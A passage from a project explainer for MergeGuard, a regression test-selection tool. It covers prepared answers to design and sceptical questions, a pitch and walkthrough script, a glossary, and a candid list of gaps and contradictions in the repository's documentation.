    One file, no server, real constraints and joins. CSV/Parquet have no
    constraints, so duplicates go unnoticed. Postgres needs a server I
    don't need yet; the build prompt says Postgres only if needed.

15. **"Why no ORM or Alembic?"**
    About 7 tables; an ORM is an extra layer to learn and defend. Alembic
    is built around an ORM; a handful of numbered SQL files with a small
    runner in `db.py` is easier to test.

16. **"Why not PyGithub?"**
    It hides caching and rate limiting, which are exactly what I needed
    to control. `gh api --cache` expires on a timer and is hard to
    inspect.

17. **"Why not just run `poetry lock` for stale locks?"**
    It resolves against today's PyPI, so I'd test dependency versions the
    PR never saw: time leakage. Dropping those commits loses 31%, all
    recent, which biases a time-ordered held-out set.

18. **"Why not a random train/test split?"**
    It leaks the future into the past. Deployment always predicts the
    future from the past, so the held-out set is the newest 30% of PRs,
    split by PR so commits of one PR never straddle it.

19. **"Why a 60-second timeout for sympy, not CI's 10?"**
    A timeout depends on runner load, not on what the PR changed. Under
    `-n auto` on a shared runner, slow tests would become "failures" that
    aren't PR-induced.

20. **"Why not `gh run download` for artifacts?"**
    Its extraction rules aren't mine to test, and it puts the token in a
    subprocess. I need the token to go to GitHub only and every zip to
    pass my own checks.

21. **"Why validate in the database and in code?"**
    Defence in depth. The SHA is checked in the dispatcher, the shell
    script, and a CHECK constraint. A bug in one layer is caught by the
    next.

**What would you do differently**

22. **"What would you do differently?"**
    Three things. Check facts at the source before building on them: I
    assumed every Poetry 1.x only warns, and five API calls to Poetry's
    source would have saved a setup. Freeze the split before looking at
    any results, which I didn't do for rich and had to disclose. And pick
    a repo with a slow suite and many failures before investing heavily;
    my week-1 note already said a 20-second suite wouldn't impress.

23. **"Anything in the process you'd change?"**
    Keep HANDOVER updated in the same commit as each step; right now it
    ends at step 8 and says "uncommitted" for steps that are committed.

**Skeptical questions**

24. **"Isn't 99% recall impossible with 11 failures?"**
    Yes, and the report says so. With 4 held-out failing commits, even a
    perfect selector can only claim 25% at 95% confidence. That's why rich
    is a pilot of the pipeline, not the evidence. The claim needs about
    300 held-out failures; at rich's yield that's about 20,600 commits,
    which is why I moved to sympy. If real failures stay scarce, the
    week-1 plan says a mutation benchmark could be added, clearly
    separated from the "real historical PRs" claim.

25. **"How do you know your labels are right?"**
    Several checks. The trial's plugin counts matched pytest's own summary
    exactly. Three commits gave identical node IDs and outcomes under
    three different setups, so the harness is deterministic. Loaded rows
    equal the raw line count (188,071). Each label requires a failure at
    head twice and a pass or absence at base, in the same environment. The
    parser rejects whole commits on any inconsistency. Limits I state
    openly: I test the commit against its merge-base, not CI's merge
    commit; one Python/OS cell; results could be forged by PR code (T4);
    one rerun can't rule out all flakiness.

26. **"What if the test suite itself is wrong?"**
    The claim is relative to the full suite: "Y% of the failures the full
    suite caught." Bugs the suite doesn't test are outside the claim, and
    tests already broken at base are excluded from labels. A suite that
    fails at every commit would never produce a label.

27. **"Couldn't a malicious PR fake its results?"**
    Yes; the results come from the job running its code, and I don't
    claim otherwise (T4). It's accepted because these are historical PRs
    whose authors couldn't anticipate me, and the parser's consistency
    checks (rerun list must equal attempt-1 failures, files must match
    statuses) catch some tampering.

28. **"Your held-out set is contaminated. Why trust anything?"**
    For rich, I don't present a held-out claim at all; it carries the
    caveat, and selector design may only use dev data. For sympy the rule
    is enforced in code: the dispatcher refuses to send anything until
    the split is frozen, and the smoke run picks dev PRs only.

29. **"Isn't GitHub's runner a weak sandbox?"**
    Yes, and THREAT.md says so: it's "an ephemeral VM with nothing
    valuable on it", which is weaker than a sandbox. PR code can reach
    the network and has sudo. What protects me is that nothing worth
    stealing is there and my laptop never runs the code.

30. **"Isn't 14 of 15 failures in a changed file proof the simple rule
    works?"**
    No. It's 15 cases from 2 PRs, on dev only, and it describes the data,
    not a selector's recall. It suggests the changed-files baseline will
    be strong, which is exactly why a fancier selector has to beat it.

31. **"How do you avoid leakage in time?"**
    `committed_at` is capped at the PR's close time; selectors may only
    use data from before a commit; installs use exactly locked or frozen
    versions, never today's resolution; the split is by PR and by time.

32. **"Why should I believe an AI wrote good code here?"**
    Because the evidence doesn't depend on who wrote it: 264 tests, a
    mutation check at every step (where it found gaps, such as 3 missed
    mutants in D-011's first pass, they were covered with new tests),
    decisions with rejected alternatives, and recorded corrections where
    the first attempt was wrong. I can explain each rule and why it's
    there.

33. **"What's the biggest risk to the project now?"**
    The same as on day one: too few real PR-induced failures. sympy was
    picked for its failure rate and slow suite, but the smoke run hasn't
    measured it yet.

### 60-second pitch

"CI runs every test on every pull request, which is slow. Running only
the tests a change can break is faster, but if you skip the one test that
catches a bug, it ships. I'm building MergeGuard, a GitHub App that picks
which tests to run, and the rule is: it may only claim a speed-up after
showing, on real historical pull requests, that it still catches at least
99% of the failures the full suite catches.

That claim needs data that doesn't exist, because CI logs expire and lint
failures hide test results. So I built a pipeline that replays history:
it re-runs every commit of every PR, and its base, on throwaway GitHub
runners in my fork, so untrusted code never touches my machine. It labels
a failure only if it fails twice and passed at the base. A pilot on rich
replayed 194 commits and 188,000 test results, and showed the pipeline
works, and also that rich has too few failures to prove 99%. So I'm now
moving to sympy, with the held-out set frozen before I look at any
result."

### 5-minute walkthrough script

**Minute 1: the problem and the claim.** Test selection saves time but can
let bugs through. Define the claim sentence. Explain why time saved means
nothing without recall, and that recall needs a denominator: failures the
full suite finds.

**Minute 2: why generate data.** CI logs: 90-day expiry, censored by lint
(0 of 16), no per-test durations. So: replay each PR commit and its base.
Draw the two-box diagram: laptop (trusted) vs fork runners (untrusted).

**Minute 3: the pipeline.** Lister → SQLite → dispatcher with the ledger
(claim, POST, check, record; `pending` never retried) → runner (validate,
anonymous fetch, install like CI, full suite, rerun failures) → harvester
(token only to GitHub, digest, safe extraction) → parser (strict, whole
commit or nothing) → labeller. Mention the label rule and the two views.

**Minute 4: what went wrong and what I learned.** Bug 001: stale Poetry
locks, a wrong assumption, reading Poetry's source, setup s3 with the
exact version rich's CI used, verified on 12 commits. Then the
contamination disclosure and the rule it created. These show the rules
are real.

**Minute 5: results and next.** rich: 11 failing commits in 5 PRs, 4
held-out, best bound 25%, 7-second suite. So rich proves the pipeline,
not the claim. sympy: slow suite, real test failures, split frozen before
replay, smoke run first. Then baselines, a better selector only if it
beats them, risk score, the App, and a time-saved vs recall curve on the
held-out set.

---

## 9. Glossary

| Term | Meaning |
|---|---|
| **Artifact** | A file bundle a GitHub Actions job uploads; here a zip `replay-<sha>` kept 7 days. |
| **At-most-once delivery** | A send that may be lost but is never repeated; the ledger's guarantee. |
| **Attempt 1 / attempt 2** | The full-suite run, and the rerun of only the tests that failed in attempt 1. |
| **Base commit** | The default-branch commit a PR commit is compared against; here the merge-base. |
| **Baseline** | A simple strategy (full suite, random, changed files) a real selector must beat. |
| **Bug 001** | Poetry ≥ 1.8 refusing rich's stale lock files; fixed by setup s3 (Poetry 1.3.1). |
| **CHECK constraint** | A database rule every row must satisfy. |
| **CI** | Continuous integration: automated checks run on each change. |
| **Clustering** | Treating commits of one PR as related, not independent, in statistics. |
| **Committed_at** | A commit's time used to order history, capped at the PR's close time. |
| **Contamination** | Having seen held-out data before freezing the split (disclosed in D-010). |
| **Controller (xdist)** | The pytest-xdist process that coordinates workers and sees every report. |
| **Counting unit** | What one "failure" means: test case, commit (primary) or PR. |
| **Data leakage** | Using information that wouldn't have been available at the time. |
| **Decision record** | An entry in DECISIONS.md: context, decision, why not, consequences. |
| **Defence in depth** | Several independent layers checking the same rule. |
| **Dev split** | The 70% of PRs you may look at and tune on. |
| **Digest** | A sha256 hash GitHub reports for an artifact; the download must match it. |
| **Dispatch** | Triggering a `workflow_dispatch` workflow with inputs via the API. |
| **Equivalent mutant** | A code change that can't alter behaviour, so no test can catch it. |
| **Fallback rate** | How often MergeGuard runs the full suite because it isn't confident. |
| **Flaky test** | A test that fails and passes on the same code. |
| **flaky_observation** | View: failed on attempt 1, passed on attempt 2. Never a label. |
| **Foreign key** | A column that must reference an existing row in another table. |
| **Fork** | Your own copy of a GitHub repo; here where replays run. |
| **`foreign_key_check`** | SQLite pragma listing dangling references; must be empty after a rebuild. |
| **GitHub App** | A program that receives GitHub webhooks and acts on repos with granted permissions. |
| **Ground truth** | The answer we score against; here the full suite's results. |
| **Harness failure** | The replay itself failed (e.g. fetch), not a fact about the commit. |
| **Head commit** | The PR commit being tested. |
| **Held-out split** | The newest 30% of PRs, never tuned on, used only for the final score. |
| **Idempotent** | Doing it twice has the same effect as once. |
| **Install fidelity** | Installing an old commit exactly as its own CI did. |
| **`install_error`** | Status when the commit couldn't be installed; kept, never dropped. |
| **Intermediate commit** | Any PR commit before the final one. |
| **JSONL** | One JSON object per line; the plugin's output format. |
| **Labelable commit** | A PR commit whose head and base both ran `ok`. |
| **Ledger** | `replay_dispatches`: what was sent, under which setup, with what result. |
| **Least privilege** | Granting only the permissions strictly needed. |
| **`lock_stale`** | Poetry warned the lock doesn't match `pyproject.toml`; 60 rich commits. |
| **Merge base** | The latest commit shared by the PR branch and the default branch. |
| **Migration** | A numbered SQL file upgrading the schema by one version. |
| **Mutation testing** | Deliberately breaking code to check the tests notice. |
| **Node ID** | pytest's test identifier, e.g. `test_ansi.py::test_decode`. |
| **`pending`** | Ledger state: claimed, outcome unknown; blocks further sends. |
| **Pinned action** | A GitHub Action referenced by full commit SHA, not a movable tag. |
| **PR (pull request)** | A proposed change to a GitHub repo. |
| **pr_induced_failure** | View: failed twice at the commit, passed or absent at base. |
| **Projection** | Estimated total commits needed: target ÷ held-out fraction ÷ yield. |
| **Quarantine** | Keeping a rejected zip without extracting it. |
| **Rate limit** | GitHub's cap on API requests per hour. |
| **Rebuild mode** | Migration runner mode for table rebuilds: FKs off, check, commit. |
| **Recall** | Failures caught ÷ failures that exist. |
| **Regression** | A test that passed at base and fails at head. |
| **Regression test selection** | Choosing a subset of tests to run for a change. |
| **Replay** | Re-running the suite at a historical commit. |
| **Risk score** | Planned step 5: a score of how risky a change is. |
| **Rootdir** | The directory pytest's node IDs are relative to (`tests` for rich, `.` for sympy). |
| **Rule of three** | 95% lower bound ≈ 1 − 3/n after catching n of n. |
| **Script injection** | Input pasted into shell text and run as a command. |
| **Setup** | A fork commit (plus tag) holding the replay scripts; one run per commit per setup. |
| **`setup_mismatch`** | Ledger state: the run used the wrong fork commit; results unusable. |
| **`setup_sha`** | The fork commit recorded in `meta.json`; must equal the current setup's. |
| **Smoke run** | A small first batch to catch setup problems cheaply. |
| **SQLite** | A database stored in one file, used through Python's `sqlite3`. |
| **STRICT table** | SQLite table that rejects values of the wrong type. |
| **Test case** | One test (node ID) at one commit. |
| **Time saved** | Percent of full-suite test time not spent. |
| **Trigger** | Database code that runs on an event; here refuses changes to `eval_split`. |
| **View** | A stored query that acts like a table. |
| **Webhook** | An HTTP request GitHub sends when something happens. |
| **Webhook signature** | An HMAC of the body proving the webhook came from GitHub. |
| **Worker (xdist)** | A pytest-xdist process that runs a share of the tests. |
| **Write-once** | Data that is never overwritten after it's first stored. |
| **xdist (pytest-xdist)** | pytest plugin that runs tests in parallel processes. |
| **Yield** | Failing commits per 100 labelable commits (rich: 4.8%). |
| **Zip bomb** | A tiny archive that expands enormously; stopped by size and ratio caps. |

---

## 10. Where the repo is unclear or contradicts itself

Things to fix, found while writing this document:

1. **HANDOVER.md stops at pilot step 8.** There is no entry for D-011
   (commit `3eead21`), so the sympy work and its current state aren't in
   the handover. Several entries still say "uncommitted" or "Not committed
   yet" for steps the git log shows as committed. The "Last session" block
   at the top describes only the scaffold and probe.
2. **sympy status isn't recorded anywhere.** The gitignored local
   database holds 756 sympy PRs (created 2026-03-23 to 2026-10-31) and
   2,860 PR commits, while D-011 says the window starts 2026-01-01 and
   search counted 1,148 PRs. No doc says whether listing finished. 0 split
   rows and 0 dispatches exist for sympy.
3. **THREAT.md numbering and status.** It has T1–T11, not T1–T9 as the
   brief summarised. Its header still says "DRAFT for pilot step 4 …
   awaiting approval", although step 4 was approved and later steps
   updated it.
4. **Workflow file location.** The brief refers to "the workflow files"
   as if under `.github/workflows/`; in this repo they are
   `replay/mergeguard-replay.yml` and `replay/sympy/mergeguard-replay.yml`,
   copied into each fork's `.github/workflows/`.
5. **DATA.md's title says "Dataset schema (v2)"**, but the file documents
   up to v6. Its tables list and migrations table still show the v2 key
   for `replay_dispatches` (`(repo_id, sha)`) and only versions 1–2; later
   versions are in separate sections further down.
6. **sympy slow tests.** D-011 says the sympy command runs "without slow
   tests (as CI)", but the workflow's `PYTEST_ARGS` is `-n auto --timeout
   60` with no marker filter. Whether sympy's own configuration skips slow
   tests by default is not recorded.
7. **D-005 still says Poetry 2.5.3 and D-001 still says `--junitxml`.**
   Both were superseded (D-007 amendment, D-005 itself). D-007 marks its
   own supersession, but D-001 and D-005 don't point forward.
8. **Pilot plan vs what ran.** Plan 02 says about 50 PRs, JUnit XML,
   `defusedxml`, and "artifacts expire in 90 days"; the build used 100
   PRs, JSONL, no XML, and `retention-days: 7`. HANDOVER records the 100
   and the JSONL change, but the plan file isn't annotated.
9. **`test_runs.os` example.** `schema.sql` comments `'ubuntu-latest'`;
   the real value stored is `ubuntu24`.
10. **Counting-unit wording.** D-010 defines a test case as (commit,
    node ID); `labeller.py`'s docstring and code use (PR, commit, test).
    They give the same counts unless one commit is in two PRs, but the
    definitions should match.
11. **Empty docs.** `ARCHITECTURE.md`, `FLOW.md`, `FAILURE.md`,
    `TESTING.md`, `ROLLBACK.md`, `DEFENSE.md` and `LEARNING.md` are empty.
    The build prompt asks you to write `LEARNING.md` in your own words
    each session, and HANDOVER lists it as waiting on you.
12. **README** is still the one-line scaffold.
13. **Test-first claim.** The brief mentions test-first development; the
    repo records tests and mutation checks for every step, but not whether
    tests were written before the code.
